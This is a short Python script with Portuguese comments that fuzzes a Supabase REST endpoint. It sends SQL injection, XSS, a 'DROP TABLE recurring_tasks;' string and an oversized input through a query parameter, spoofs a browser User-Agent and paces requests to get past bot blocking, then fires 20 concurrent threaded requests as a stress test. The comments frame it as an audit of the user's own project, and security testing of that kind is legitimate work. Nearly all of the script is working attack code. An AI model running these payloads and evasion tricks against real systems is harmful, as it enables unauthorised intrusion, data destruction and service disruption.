import requests
import threading
import time

# Configurações do alvo
URL = "https://xxxxxxxxxxxx" # Seu request URL
HEADERS = {
    "apikey": "api_key_alvo_aqui", # Substitua pelo seu API Key do Supabase
    "Authorization": "Bearer ", # Substitua pelo seu Bearer Token do Supabase
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36", # Para enganar o bloqueio de bots
}

# Lista de entradas maliciosas para testar se o banco de dados quebra
payloads = [
    "' OR 1=1 --",              # Teste de SQL Injection
    "<script>alert(1)</script>", # Teste de XSS
    "DROP TABLE recurring_tasks;", # Teste de Destruição
    "A" * 500                    # Teste de Estouro de Limite (Buffer)
]

print("Iniciando Fuzzing furtivo (1 requisição a cada 2 segundos)...")

for payload in payloads:
    # Injetando o payload malicioso em um parâmetro de busca
    url_ataque = f"{URL}?select=*&nome=eq.{payload}"
    
    try:
        response = requests.get(url_ataque, headers=HEADERS)
        print(f"[*] Payload: {payload[:20]}... | Status: {response.status_code}")
        
        # Pausa estratégica para não acionar o bloqueio de bots
        time.sleep(2)
        
    except Exception as e:
        print(f"[X] Erro de conexão bloqueada: {e}")

print("Auditoria finalizada.")

# Outro teste de stress para verificar se o banco de dados aguenta múltiplas requisições simultâneas

def disparar_requisicao(id_requisicao):
    try:
        response = requests.get(URL, headers=HEADERS)
        print(f"Req {id_requisicao}: Status {response.status_code}")
    except Exception as e:
        print(f"Req {id_requisicao}: Erro {e}")

def rodar_teste(num_requisicoes):
    threads = []
    print(f"Iniciando teste com {num_requisicoes} requisições...")
    
    for i in range(num_requisicoes):
        t = threading.Thread(target=disparar_requisicao, args=(i,))
        threads.append(t)
        t.start()

    for t in threads:
        t.join()
    print("Teste finalizado.")

if __name__ == "__main__":
    rodar_teste(20) # Envia 20 requisições quase simultâneas